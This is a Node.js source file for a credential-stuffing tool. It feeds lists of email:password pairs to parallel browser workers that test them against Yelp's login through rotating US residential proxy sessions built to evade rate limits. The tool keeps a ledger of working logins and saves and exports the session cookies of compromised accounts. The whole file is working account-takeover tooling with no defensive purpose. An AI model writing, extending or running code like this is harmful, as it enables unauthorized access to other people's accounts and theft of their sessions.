'use strict';
// Fast precheck orchestration: warm-Chrome workers ported from the
// yelp-credential-validation runner, one sticky GeoNode session per chunk,
// public artifacts redacted of passwords/cookies and a durable SQLite ledger.

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { spawn, spawnSync } = require('child_process');
const { now, sleep } = require('../core/util');
const { AppError, CODES } = require('../core/errors');
const { ProxyPool } = require('../state/proxies');

const GEO_HOST = 'us.proxy.geonode.io';
const GEO_PORT = 10000;
const DEFINITIVE = new Set(['valid', 'invalid', 'closed']);
const VERDICT_KEYS = ['valid', 'invalid', 'closed', 'link', 'unable', 'error'];

function maskEmail(e) {
  const s = String(e || '');
  const at = s.indexOf('@');
  return at > 0 ? `${s[0]}***@${s.slice(at + 1)}` : '***';
}

function readGeoNode(cfg) {
  const file = path.join(cfg.dataDir, 'geonode.json');
  let g;
  try { g = JSON.parse(fs.readFileSync(file, 'utf8')); } catch (e) {
    throw new AppError(CODES.CONFIG_ERROR, `geonode credentials unreadable: ${file}`, {
      hint: 'Save {"host":"us.proxy.geonode.io","port":10000,"username":"...","password":"..."} (gitignored).',
    });
  }
  if (!g.username || !g.password) {
    throw new AppError(CODES.CONFIG_ERROR, 'geonode username/password missing', { hint: 'Fill agent/data/geonode.json.' });
  }
  return g;
}

function makeSession(geo) {
  const rnd = crypto.randomBytes(4).toString('hex');
  const user = `${geo.username}-country-us-session-${rnd}-lifetime-30`;
  return {
    host: GEO_HOST,
    port: GEO_PORT,
    user,
    pass: geo.password,
    ref: `geonode-us:10000:${rnd}`,
  };
}

// Probe a fresh sticky session before spending rows. 200 = clean login page.
function probeSession(geo, maxTries = 6) {
  for (let i = 0; i < maxTries; i++) {
    const s = makeSession(geo);
    const r = spawnSync('curl.exe', [
      '-s', '-o', 'NUL', '-w', '%{http_code}', '--max-time', '35',
      '-x', `http://${s.host}:${s.port}`, '-U', `${s.user}:${s.pass}`,
      'https://www.yelp.com/login/',
    ], { encoding: 'utf8', timeout: 45000 });
    const code = String(r.stdout || '').trim() || '000';
    if (code === '200') return s;
  }
  return null;
}

function parseSourceAccounts(file, { skipLines = 0, limit = 0 } = {}) {
  const abs = path.resolve(file);
  if (!fs.existsSync(abs)) throw new AppError(CODES.CONFIG_ERROR, `accounts file not found: ${file}`);
  const raw = fs.readFileSync(abs, 'utf8').replace(/^\uFEFF/, '').split(/\r?\n/);
  const start = Math.max(0, Number(skipLines) || 0);
  const seen = new Set();
  const rows = [];
  let dupInFile = 0;
  for (let i = start; i < raw.length; i++) {
    const line = raw[i].trim();
    if (!line || line.startsWith('#')) continue;
    const c = line.indexOf(':');
    if (c <= 0) continue;
    const email = line.slice(0, c).trim();
    const pass = line.slice(c + 1);
    if (!email || !pass || !email.includes('@')) continue;
    const key = email.toLowerCase();
    if (seen.has(key)) { dupInFile++; continue; }
    seen.add(key);
    rows.push({ email, key, pass, line: i + 1 });
    if (limit && rows.length >= limit) break;
  }
  return { rows, dupInFile, source: abs };
}

async function sheetEmails(cfg, log) {
  try {
    const ss = require('../ops/sheetSync');
    const conf = ss.loadSheetConfig(cfg);
    if (!conf.spreadsheetId) return new Set();
    const token = await ss.getAccessToken(conf);
    const tab = String(conf.tab || 'Tài khoản');
    const r = await fetch(`https://sheets.googleapis.com/v4/spreadsheets/${conf.spreadsheetId}/values/${encodeURIComponent(tab)}!A1:H400`, { headers: { authorization: `Bearer ${token}` } });
    if (!r.ok) throw new Error(`HTTP ${r.status}`);
    const j = await r.json();
    const out = new Set();
    for (const v of (j.values || []).slice(1)) {
      const e = String((v && v[0]) || '').trim().toLowerCase();
      if (e) out.add(e);
    }
    return out;
  } catch (e) {
    if (log && typeof log.warn === 'function') log.warn('precheck_sheet_dedupe_failed', { err: String(e && e.message || e).slice(0, 120) });
    return new Set();
  }
}

function loadDedupe(ctx) {
  const sheet = new Set();
  const db = new Map();
  const ledger = new Set();
  try {
    for (const r of ctx.bridge.db.prepare('SELECT email, state, link_attempts FROM accounts').all()) {
      db.set(String(r.email).trim().toLowerCase(), { state: String(r.state || ''), linkAttempts: Number(r.link_attempts || 0) });
    }
  } catch (e) { /* empty DB */ }
  try {
    for (const r of ctx.bridge.db.prepare("SELECT lower(email) email FROM precheck_results WHERE verdict IN ('valid','invalid','closed')").all()) {
      ledger.add(String(r.email).trim().toLowerCase());
    }
  } catch (e) { /* pre-v13 */ }
  return { sheet, db, ledger };
}

async function selectAccounts(ctx, opts = {}) {
  const parsed = parseSourceAccounts(opts.accounts, { skipLines: opts.skipLines || 0, limit: 0 });
  const limit = Math.max(0, Number(opts.limit || 0));
  const dedupe = { sheet: 0, db: 0, ledger: 0, internal: parsed.dupInFile };
  let sheetSet = new Set();
  const d = loadDedupe(ctx);
  if (!opts.noDedupe) {
    sheetSet = await sheetEmails(ctx.cfg, ctx.log);
  }
  const selected = [];
  for (const row of parsed.rows) {
    if (!opts.noDedupe) {
      if (sheetSet.has(row.key)) { dedupe.sheet++; continue; }
      const a = d.db.get(row.key);
      if (a && ((a.state && a.state !== 'new') || a.linkAttempts > 0)) { dedupe.db++; continue; }
      if (d.ledger.has(row.key)) { dedupe.ledger++; continue; }
    }
    selected.push(row);
    if (limit && selected.length >= limit) break;
  }
  return { selected, dedupe, totalSourceRows: parsed.rows.length, source: parsed.source };
}

function sanitizeVerdict(row) {
  let v = String(row.verdict || '').toLowerCase();
  if (!VERDICT_KEYS.includes(v)) {
    if (row.success) v = 'valid';
    else if (row.closed) v = 'closed';
    else if (row.validated) v = 'invalid';
    else if (row.link) v = 'link';
    else if (row.unable) v = 'unable';
    else v = 'error';
  }
  if (v === 'valid' && !row.success) v = 'error';
  return v;
}

function verifyCookieForRow(row) {
  // Worker enforces verified successfully; cookie secret file must exist for valid.
  return row && row.verdict === 'valid' && row.cookieSaved === true;
}

function readJsonLines(file) {
  const out = [];
  try {
    const txt = fs.readFileSync(file, 'utf8');
    for (const line of txt.split(/\r?\n/)) {
      if (!line.trim()) continue;
      try { out.push(JSON.parse(line)); } catch (e) { /* skip malformed */ }
    }
  } catch (e) { /* missing */ }
  return out;
}

function runWorker({ workerIdx, chunkFile, outFile, secretFile, session, chunkCount, timeoutMs }) {
  return new Promise(resolve => {
    const env = {
      ...process.env,
      BID: String(workerIdx),
      LIST: chunkFile,
      OUT: outFile,
      SECRET_OUT: secretFile,
      PU: session.user,
      PW: session.pass,
      PROXY_HOST: session.host,
      PROXY_PORT: String(session.port),
      // BUDGET is POSTs per sticky IP (retries count): one chunk session can
      // spend the measured 250-POST budget even for a small test chunk.
      BUDGET: String(Math.max(250, chunkCount)),
      RELOAD_EVERY: '100',
      PACE: '0',
      TZID: process.env.PRE_TZID || 'America/Chicago',
      LOCALE: process.env.PRE_LOCALE || 'en-US',
      GATE: '1',
    };
    const child = spawn(process.execPath, [path.join(__dirname, 'worker.js')], {
      cwd: path.resolve(__dirname, '..', '..', '..'),
      env,
      stdio: 'ignore',
      windowsHide: true,
    });
    let timedOut = false;
    const timer = setTimeout(() => {
      timedOut = true;
      try { require('../ops/hygiene').killProcessTree(child.pid); } catch (e) { try { child.kill(); } catch (x) {} }
    }, Math.max(30000, Number(timeoutMs || 1200000)));
    child.on('error', () => { clearTimeout(timer); resolve({ code: -1, timedOut }); });
    child.on('close', code => { clearTimeout(timer); resolve({ code: Number(code || 0), timedOut }); });
  });
}

async function runPrecheck(ctx, opts = {}) {
  const t0 = now();
  const workers = Math.max(1, Math.min(8, Number(opts.workers || 2)));
  const chunkSize = Math.max(1, Math.min(1000, Number(opts.chunk || 250)));
  const linkStopPct = opts.linkStopPct == null ? 0.15 : Number(opts.linkStopPct);
  const sel = await selectAccounts(ctx, opts);
  if (!sel.selected.length) {
    return {
      runId: null, dryRun: !!opts.dryRun, total: 0, selected: 0, skippedDedupe: sel.dedupe,
      counts: { valid: 0, invalid: 0, closed: 0, link: 0, unable: 0, error: 0 },
      definitive: 0, verdictComplete: false, rows: [], elapsedMs: now() - t0,
    };
  }
  if (opts.dryRun) {
    return {
      runId: null, dryRun: true, total: sel.selected.length, selected: sel.selected.length,
      skippedDedupe: sel.dedupe, counts: { valid: 0, invalid: 0, closed: 0, link: 0, unable: 0, error: 0 },
      definitive: 0, verdictComplete: false,
      rows: sel.selected.map(r => ({ line: r.line, email: opts.reveal ? r.email : maskEmail(r.email) })),
      elapsedMs: now() - t0,
    };
  }
  const geo = readGeoNode(ctx.cfg);
  const runId = opts.runId ? String(opts.runId) : `pre-${new Date().toISOString().replace(/[-:.TZ]/g, '').slice(0, 14)}-${crypto.randomBytes(3).toString('hex')}`;
  const runDir = path.join(ctx.root, '_local', 'runs', runId);
  fs.mkdirSync(runDir, { recursive: true });
  const nowAt = now();
  ctx.bridge.db.prepare(`INSERT INTO precheck_runs(run_id,source,started_at,status,config_json,updated_at)
    VALUES(?,?,?,?,?,?)`).run(
    runId, path.basename(sel.source), nowAt, 'running',
    JSON.stringify({ workers, chunkSize, linkStopPct, provider: 'geonode-us' }), nowAt,
  );

  const chunks = [];
  for (let i = 0; i < sel.selected.length; i += chunkSize) chunks.push(sel.selected.slice(i, i + chunkSize));
  const counts = { valid: 0, invalid: 0, closed: 0, link: 0, unable: 0, error: 0 };
  const allRows = [];
  const chunkSummaries = [];
  const insertResult = ctx.bridge.db.prepare(`INSERT INTO precheck_results
    (run_id,email,verdict,code,attempts,proxy_ref,latency_ms,token_ms,post_ms,zss_present,cookie_json,cookie_saved_at,created_at,updated_at)
    VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?)
    ON CONFLICT(run_id,email) DO UPDATE SET
      verdict=excluded.verdict, code=excluded.code, attempts=excluded.attempts, proxy_ref=excluded.proxy_ref,
      latency_ms=excluded.latency_ms, token_ms=excluded.token_ms, post_ms=excluded.post_ms, zss_present=excluded.zss_present,
      cookie_json=COALESCE(excluded.cookie_json, precheck_results.cookie_json),
      cookie_saved_at=COALESCE(excluded.cookie_saved_at, precheck_results.cookie_saved_at), updated_at=excluded.updated_at`);
  const tx = (fn) => { try { ctx.bridge.db.exec('BEGIN IMMEDIATE'); fn(); ctx.bridge.db.exec('COMMIT'); } catch (e) { try { ctx.bridge.db.exec('ROLLBACK'); } catch (x) {} throw e; } };

  let stopReason = null;
  let chunkSeq = 0;
  let finalized = 0;
  for (let pos = 0; pos < chunks.length; pos += workers) {
    if (stopReason) break;
    const wave = chunks.slice(pos, pos + workers);
    const jobs = wave.map((chunk, w) => {
      const idx = chunkSeq++;
      const chunkFile = path.join(runDir, `chunk-${String(idx).padStart(3, '0')}.txt`);
      const outFile = path.join(runDir, `w-${String(idx).padStart(3, '0')}.jsonl`);
      const secretFile = path.join(runDir, `.secret-${String(idx).padStart(3, '0')}.jsonl`);
      fs.writeFileSync(chunkFile, chunk.map(x => `${x.email}:${x.pass}`).join('\n') + '\n');
      const session = probeSession(geo, 6);
      if (!session) return { chunk, idx, chunkFile, outFile, secretFile, session: null };
      return { chunk, idx, chunkFile, outFile, secretFile, session };
    });
    for (const j of jobs) {
      if (!j.session) {
        stopReason = 'proxy_unavailable';
        break;
      }
    }
    if (stopReason) break;
    // Launch workers in parallel within the wave.
    const results = await Promise.all(jobs.map(async j => {
      const r = await runWorker({
        workerIdx: jobs.indexOf(j) % workers, chunkFile: j.chunkFile, outFile: j.outFile, secretFile: j.secretFile,
        session: j.session, chunkCount: j.chunk.length, timeoutMs: opts.workerTimeoutMs,
      });
      return { ...j, ...r };
    }));
    for (const res of results) {
      const publicRows = readJsonLines(res.outFile);
      const secretRows = readJsonLines(res.secretFile);
      const cookiesByEmail = new Map();
      for (const s of secretRows) {
        if (s && s.email && Array.isArray(s.cookies)) cookiesByEmail.set(String(s.email).toLowerCase(), s.cookies);
      }
      // Remove the transient cookie file as soon as it is imported.
      try { fs.rmSync(res.secretFile, { force: true }); } catch (e) {}
      const summary = publicRows.find(x => x && x.event === 'summary') || null;
      const byEmail = new Map();
      for (const r of publicRows) {
        if (!r || !r.email) continue;
        byEmail.set(String(r.email).toLowerCase(), r);
      }
      const resolved = [];
      for (const cred of res.chunk) {
        const wr = byEmail.get(cred.key);
        let verdict = 'error';
        let code = 'UNRESOLVED';
        if (wr) {
          verdict = sanitizeVerdict(wr);
          code = verdict === 'valid' ? 'OK' : verdict === 'invalid' ? 'BADPASSWORD' : verdict === 'closed' ? 'CLOSED'
            : verdict === 'link' ? 'MAGIC_LINK' : verdict === 'unable' ? 'UNABLE' : (wr.code || 'UNKNOWN');
          if (verdict === 'valid' && !verifyCookieForRow(wr)) { verdict = 'error'; code = 'VALID_WITHOUT_COOKIE'; }
        }
        const cookies = verdict === 'valid' ? (cookiesByEmail.get(cred.key) || null) : null;
        if (verdict === 'valid' && !cookies) { verdict = 'error'; code = 'COOKIE_MISSING'; }
        const row = {
          line: cred.line, email: cred.email, key: cred.key,
          verdict, code,
          attempts: 1,
          proxyRef: res.session.ref,
          latencyMs: wr && Number.isFinite(Number(wr.ms)) ? Number(wr.ms) : null,
          tokenMs: wr && Number.isFinite(Number(wr.tokMs)) ? Number(wr.tokMs) : null,
          postMs: wr && Number.isFinite(Number(wr.postMs)) ? Number(wr.postMs) : null,
          zssPresent: !!(wr && Number(wr.zssLen) >= 20),
          cookies,
        };
        if (verdict === 'valid' && row.cookies && !row.zssPresent) { row.zssPresent = true; }
        resolved.push(row);
      }
      const at = now();
      tx(() => {
        for (const row of resolved) {
          insertResult.run(
            runId, row.email, row.verdict, row.code, row.attempts, row.proxyRef,
            row.latencyMs, row.tokenMs, row.postMs, row.zssPresent ? 1 : 0,
            row.cookies ? JSON.stringify(row.cookies) : null, row.cookies ? at : null, at, at,
          );
          if (row.verdict === 'invalid' || row.verdict === 'closed') {
            try { ctx.bridge.upsertAccount({ email: row.email, pass: res.chunk.find(x => x.key === row.key).pass, state: 'dead' }); } catch (e) { /* ledger remains truth */ }
          }
        }
      });
      for (const row of resolved) {
        counts[row.verdict]++;
        if (DEFINITIVE.has(row.verdict)) finalized++;
        allRows.push({
          line: row.line,
          email: opts.reveal ? row.email : maskEmail(row.email),
          verdict: row.verdict,
          code: row.code,
          latencyMs: row.latencyMs,
          tokenMs: row.tokenMs,
          postMs: row.postMs,
          cookieSaved: !!row.cookies,
          proxyRef: row.proxyRef,
        });
      }
      chunkSummaries.push({
        chunk: res.idx, exitCode: res.code, timedOut: res.timedOut,
        rows: resolved.length,
        counts: resolved.reduce((o, r) => { o[r.verdict] = (o[r.verdict] || 0) + 1; return o; }, {}),
        workerSummary: summary ? {
          processed: summary.processed, posted: summary.posted, success: summary.success,
          validated: summary.validated, closed: summary.closed, unable: summary.unable,
          link: summary.link, unknown: summary.unknown, avgTokMs: summary.avgTokMs,
          avgPostMs: summary.avgPostMs, avgMs: summary.avgMs, secs: summary.secs,
          blocked: !!summary.blocked, unresolved: summary.unresolved || 0,
        } : null,
      });
    }
    const nonDef = counts.link + counts.unable + counts.error;
    const denom = finalized + counts.link + counts.unable;
    if (denom > 0 && counts.link / denom > linkStopPct) {
      stopReason = 'link_over_15pct';
      break;
    }
  }

  const definitive = counts.valid + counts.invalid + counts.closed;
  const verdictComplete = allRows.length === sel.selected.length && definitive === sel.selected.length;
  const finishedAt = now();
  const totals = {
    selected: sel.selected.length, total: allRows.length, ...counts, definitive,
    nonDefinitive: counts.link + counts.unable + counts.error, verdictComplete,
    stopReason, elapsedMs: finishedAt - t0,
  };
  try {
    ctx.bridge.db.prepare('UPDATE precheck_runs SET finished_at=?, status=?, totals_json=?, updated_at=? WHERE run_id=?')
      .run(finishedAt, stopReason ? 'stopped' : 'done', JSON.stringify(totals), finishedAt, runId);
  } catch (e) { /* best effort */ }
  try {
    fs.writeFileSync(path.join(runDir, 'report.json'), JSON.stringify({
      runId, source: path.basename(sel.source), startedAt: t0, finishedAt,
      workers, chunkSize, linkStopPct, skippedDedupe: sel.dedupe,
      totals, chunks: chunkSummaries,
      rows: allRows.map(r => ({ line: r.line, email: maskEmail(r.email), verdict: r.verdict, code: r.code, latencyMs: r.latencyMs, cookieSaved: r.cookieSaved })),
    }, null, 2));
  } catch (e) { /* best effort */ }
  return {
    runId, dryRun: false, dir: runDir, source: sel.source, selected: sel.selected.length,
    skippedDedupe: sel.dedupe, total: allRows.length, counts, definitive, verdictComplete,
    stopReason, rows: allRows, chunkSummaries, elapsedMs: finishedAt - t0, totals,
  };
}

function ledgerRun(ctx, runId) {
  const run = ctx.bridge.db.prepare('SELECT * FROM precheck_runs WHERE run_id=?').get(String(runId));
  if (!run) return null;
  const rows = ctx.bridge.db.prepare('SELECT email, verdict, code, latency_ms, token_ms, post_ms, zss_present, cookie_saved_at, proxy_ref FROM precheck_results WHERE run_id=? ORDER BY id').all(String(runId));
  let config = {}; let totals = {};
  try { config = run.config_json ? JSON.parse(run.config_json) : {}; } catch (e) {}
  try { totals = run.totals_json ? JSON.parse(run.totals_json) : {}; } catch (e) {}
  return { ...run, config, totals, rows };
}

function ledgerValidCredentials(ctx, runId) {
  const rows = ctx.bridge.db.prepare("SELECT email, cookie_json FROM precheck_results WHERE run_id=? AND verdict='valid' ORDER BY id").all(String(runId));
  const out = new Map();
  for (const r of rows) {
    let cookies = null;
    try { cookies = r.cookie_json ? JSON.parse(r.cookie_json) : null; } catch (e) { cookies = null; }
    out.set(String(r.email).trim().toLowerCase(), { email: r.email, cookies });
  }
  return out;
}

module.exports = {
  runPrecheck, selectAccounts, parseSourceAccounts, sanitizeVerdict, ledgerRun, ledgerValidCredentials,
  readGeoNode, makeSession, probeSession, maskEmail, GEO_HOST, GEO_PORT, DEFINITIVE, VERDICT_KEYS,
};
